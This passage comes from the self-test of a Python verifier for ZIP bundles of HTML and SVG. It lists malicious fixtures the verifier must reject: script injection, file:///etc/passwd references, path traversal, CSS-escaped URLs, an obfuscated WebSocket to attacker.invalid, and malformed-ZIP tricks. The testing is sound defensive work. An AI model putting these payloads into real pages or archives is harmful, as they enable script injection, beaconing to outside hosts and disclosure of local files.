            ("svg_file_css",mutated("svg_file_css",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><style>.x{fill:url(file:///etc/passwd)}</style></svg>'}),refresh=True),"non-fragment CSS URL"),
            ("html_inline_svg",mutated("html_inline_svg",change=lambda x:x.update({"pilot-video.html":b'<svg><script>alert(1)</script></svg><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"active embedded content"),
            ("iframe_srcdoc",mutated("iframe_srcdoc",change=lambda x:x.update({"pilot-video.html":b'<iframe srcdoc="<script>alert(1)</script>"></iframe><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"srcdoc"),
            ("object_data",mutated("object_data",change=lambda x:x.update({"pilot-video.html":b'<object data="data:text/html,boom"></object><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"active embedded content"),
            ("file_scheme_url",mutated("file_scheme_url",change=lambda x:x.update({"pilot-video.html":b'<img src="file:///etc/passwd"><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"HTML external/active"),
            ("meta_refresh",mutated("meta_refresh",change=lambda x:x.update({"pilot-video.html":b'<meta http-equiv="refresh" content="0;url=https://example.invalid"><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"refresh navigation"),
            ("duplicate_attribute",mutated("duplicate_attribute",change=lambda x:x.update({"pilot-video.html":b'<meta http-equiv="refresh" http-equiv="default"><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"duplicate HTML attribute"),
            ("css_escape",mutated("css_escape",change=lambda x:x.update({"pilot-video.html":b'<div style="background:u\\72l(https://example.invalid/x)"></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"CSS escapes are forbidden"),
            ("html_style_self_closing_rawtext_bypass",mutated("html_style_self_closing_rawtext_bypass",change=lambda x:x.update({"pilot-video.html":b'<style/>body{background:url(https://example.invalid/x)}<img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"style=self-closing syntax forbidden for non-void HTML element"),
            ("malformed_html",mutated("malformed_html",change=lambda x:x.update({"pilot-video.html":b'<div><span></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"malformed HTML nesting"),
            ("srcset",mutated("srcset",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg" srcset="scene-01.svg 1x, //example.invalid/x 2x"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"HTML external/active"),
            ("html_imagesrcset_remote",mutated("html_imagesrcset_remote",change=lambda x:x.update({"pilot-video.html":b'<link rel="preload" as="image" imagesrcset="https://example.invalid/x 1x"><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"unsafe local or external URL"),
            ("html_relative_traversal",mutated("html_relative_traversal",change=lambda x:x.update({"pilot-video.html":b'<img src="../outside.svg"><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"unsafe local or external URL"),
            ("html_backslash_path",mutated("html_backslash_path",change=lambda x:x.update({"pilot-video.html":b'<img src="..\\\\outside.svg"><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"unsafe local or external URL"),
            ("html_base_override",mutated("html_base_override",change=lambda x:x.update({"pilot-video.html":b'<base href="../../outside/"><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"base URL override"),
            ("html_css_remote_url_inline",mutated("html_css_remote_url_inline",change=lambda x:x.update({"pilot-video.html":b'<div style="background:url(https://example.invalid/x)"></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"non-fragment CSS URL"),
            ("html_css_remote_url_style_block",mutated("html_css_remote_url_style_block",change=lambda x:x.update({"pilot-video.html":b'<style>.x{background:url(https://example.invalid/x)}</style><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"non-fragment CSS URL"),
            ("html_css_relative_url",mutated("html_css_relative_url",change=lambda x:x.update({"pilot-video.html":b'<div style="background:url(../outside.png)"></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"non-fragment CSS URL"),
            ("svg_xml_stylesheet",mutated("svg_xml_stylesheet",change=lambda x:x.update({"scene-02.svg":b'<?xml-stylesheet type="text/css" href="file:///etc/passwd"?>\\n<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"/>'}),refresh=True),"stylesheet processing instruction"),
            ("svg_relative_href",mutated("svg_relative_href",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><image href="../outside.png"/></svg>'}),refresh=True),"non-fragment SVG href"),
            ("svg_css_relative_url",mutated("svg_css_relative_url",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><style>.x{fill:url(../outside.svg)}</style></svg>'}),refresh=True),"non-fragment CSS URL"),
            ("svg_presentation_css_escape",mutated("svg_presentation_css_escape",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><rect fill="url(\\68ttps://attacker.invalid/x)"/></svg>'}),refresh=True),"CSS escapes are forbidden"),
            ("svg_presentation_remote_url",mutated("svg_presentation_remote_url",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><rect fill="url(https://attacker.invalid/x)"/></svg>'}),refresh=True),"non-fragment CSS URL"),
            ("svg_marker_remote_url",mutated("svg_marker_remote_url",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><defs><marker id="m"/></defs><path marker="url(https://attacker.invalid/x)"/></svg>'}),refresh=True),"non-fragment CSS URL"),
            ("svg_marker_relative_url",mutated("svg_marker_relative_url",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><defs><marker id="m"/></defs><path marker="url(../outside.svg)"/></svg>'}),refresh=True),"non-fragment CSS URL"),
            ("svg_color_profile_remote_url",mutated("svg_color_profile_remote_url",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><rect color-profile="url(https://attacker.invalid/profile.icc)"/></svg>'}),refresh=True),"non-fragment CSS URL"),
            ("svg_doctype_entity",mutated("svg_doctype_entity",change=lambda x:x.update({"scene-02.svg":b'<!DOCTYPE svg [<!ENTITY x "x">]><svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"/>'}),refresh=True),"DTD/entity/stylesheet"),
            ("svg_style_nested_markup",mutated("svg_style_nested_markup",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><style><g>@import url("https://example.invalid/x");</g></style></svg>'}),refresh=True),"nested SVG style content forbidden"),
            ("svg_wrong_root_name",mutated("svg_wrong_root_name",change=lambda x:x.update({"scene-02.svg":b'<notsvg xmlns="http://www.w3.org/2000/svg" width="960" height="540"/>'}),refresh=True),"invalid SVG namespace/root/dimensions"),
            ("svg_xml_base",mutated("svg_xml_base",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xml="http://www.w3.org/XML/1998/namespace" width="960" height="540"><image xml:base="file:///etc/" href="#local"/></svg>'}),refresh=True),"xml:base is forbidden"),
            ("inline_module_import",mutated("inline_module_import",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><script>import "https://example.invalid/x";const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"network/worker API"),
            ("inline_new_image",mutated("inline_new_image",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><script>const image = new Image(); image.src = "https://example.invalid/x";const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"network/worker API"),
            ("inline_location_navigation",mutated("inline_location_navigation",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><script>window.location.href = "https://example.invalid";const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"network/worker API"),
            ("inline_obfuscated_websocket",mutated("inline_obfuscated_websocket",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><script>new globalThis["Web"+"Socket"]("wss://attacker.invalid/socket");const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"pinned local scene selector"),
            ("central_filename_nul_suffix",central_nul_suffix,"ZIP central-directory filename normalization forbidden"),
            ("too_many_entries",mutated("too_many_entries",lambda z:z.writestr("extra.bin",b"x")),"entry-count"),
            ("declared_size_underflow",size_underflow,"stored ZIP size mismatch"),
            ("deflated_size_underflow",deflated_underflow,"actual ZIP member exceeds declared size"),
            ("unsupported_compression",unsupported,"unsupported ZIP compression method"),
            ("encrypted_member",encrypted,"encrypted ZIP member forbidden"),
            ("unsupported_flags",unsupported_flags,"unsupported ZIP general-purpose flags"),
            ("member_central_overlap",central_overlap,"ZIP member data overlaps central directory"),
            ("unicode_path_local_only",unicode_path_local_only,"ZIP local/central Unicode Path metadata mismatch"),
            ("unicode_path_mismatch",unicode_path_mismatch,"Unicode Path filename mismatch"),
            ("orphan_local_record",orphan_local_record,"unaccounted ZIP bytes before central directory"),
            ("member_region_overlap",region_overlap,"overlapping ZIP member regions"),
            ("bad_crc",crc,"ZIP local/central size or CRC mismatch")
        ]
        for name,path,needle in cases:
            try: verify(path)
            except Reject as e:
                if needle not in str(e): raise AssertionError(f"{name}: wrong rejection: {e}")
            else: raise AssertionError(f"{name}: malicious fixture unexpectedly accepted")
            results[name]="REJECTED_AS_EXPECTED"
        oversized=d+"/oversized.zip"
        with open(oversized,"wb") as stream: stream.truncate(MAX_ARCHIVE_BYTES+1)
        try: verify(oversized)
        except Reject as e:
            if "compressed archive size limit" not in str(e): raise AssertionError(f"oversized: wrong rejection: {e}")
        else: raise AssertionError("oversized archive unexpectedly accepted")
        results["oversized_archive"]="REJECTED_AS_EXPECTED"
        return {"result":"PASS","cases":results,"synthetic_fixture":"PASS","scope":"verifier_only_not_adm_zip_or_hyperframes"}

def main():
    p=argparse.ArgumentParser(description=__doc__); p.add_argument("bundle",nargs="?"); p.add_argument("--require-ffprobe",action="store_true"); p.add_argument("--self-test",action="store_true"); a=p.parse_args()
    try: result=self_test() if a.self_test else verify(a.bundle,a.require_ffprobe) if a.bundle else p.error("bundle path required")
    except Reject as e: print(json.dumps({"result":"FAIL","error":str(e)},indent=2),file=sys.stderr); return 1
    except (OSError, zipfile.BadZipFile, RuntimeError, NotImplementedError, EOFError, zlib.error) as e:
        print(json.dumps({"result":"FAIL","error":f"{type(e).__name__}: {e}"},indent=2),file=sys.stderr); return 1
    print(json.dumps(result,indent=2)); return 0

if __name__ == "__main__":
    raise SystemExit(main())
